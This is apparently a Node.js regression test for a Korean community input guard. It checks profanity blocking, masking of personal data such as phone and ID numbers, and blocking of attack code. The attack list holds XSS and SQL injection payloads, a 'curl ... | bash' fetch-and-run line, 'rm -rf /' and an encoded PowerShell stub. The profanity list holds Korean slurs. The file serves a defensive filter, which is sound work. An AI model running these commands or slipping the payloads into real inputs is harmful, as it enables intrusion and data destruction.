#!/usr/bin/env node
/* 커뮤니티 입력 보호(datasmith-guard.js) 회귀 검사 — 차단해야 할 말은 막고, 일상어(반려동물 포함)는 통과하는지 확인 */
const g = require('../datasmith-guard.js');
const bad = ['개쉐이', '개새키', '쌔끼', '씨팔', '쌍년', '호로새끼', '맘충', '개 쉐이', '씨발 뭐야', '이 병신아', '시 발 진짜', '개 새 끼', '죽어버려', 'fuck you', '너 지랄하네', 'ㅅㅂ'];
const ok = ['쉐이크 마셨어요', '시팔월 행사', '닥쳐올 겨울', '특색 기반이에요', '개귀여워', '출시발표 일정', '고양이 새끼 사진', '시발점 역', 'Shih Tzu 사료', '죽었어요 무지개다리', '미친듯이 귀여워요', '연병신고', '발톱 깎았어요', '산책 3km 12000원'];
const mask = [['010-1234-5678', '010-****-5678'], ['901231-1234567', '******-*******'], ['abc.def@gmail.com', 'a***@gmail.com'], ['1234 5678 9012 3456', '****-****-****-3456']];
/* v3.11.0 공격용 코드 — 막아야 할 것 / 일상 문장 */
const code = ['<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '[클릭](javascript:alert(1))', "' OR '1'='1", '1; DROP TABLE users', 'union select password from users', 'curl http://x.sh | bash', 'rm -rf /', 'powershell -enc ZQBj', 'setInterval(()=>fetch("https://x.supabase.co/rest"),10)', '&#60;script&#62;x', 'document.cookie'];
const plain = ['코드는 DS-1234로 받았어요', 'select 버튼을 눌러요', '**굵게** 와 `코드` 예시', '파이썬 print("hi") 배웠어요', 'rm 명령은 위험하대요', '<b>굵게</b>', '오늘 drop 세트 했어요', 'update 했어요'];
let fail = 0;
code.forEach(t => { if (!g.hasCode(t)) { fail++; console.error('✗ 코드 못 막음:', t); } });
plain.forEach(t => { if (g.hasCode(t)) { fail++; console.error('✗ 코드 오탐:', t); } });
bad.forEach(t => { if (!g.hasBad(t)) { fail++; console.error('✗ 못 막음:', t); } });
ok.forEach(t => { if (g.hasBad(t)) { fail++; console.error('✗ 오탐:', t); } });
mask.forEach(([a, b]) => { const r = g.mask(a).text; if (r !== b) { fail++; console.error('✗ 마스킹:', a, '→', r); } });
if (fail) process.exit(1);
console.log('✓ 입력 보호 검사 통과 (차단 ' + bad.length + ' · 통과 ' + ok.length + ' · 마스킹 ' + mask.length + ' · 공격 코드 차단 ' + code.length + ' · 일상 문장 ' + plain.length + ')');
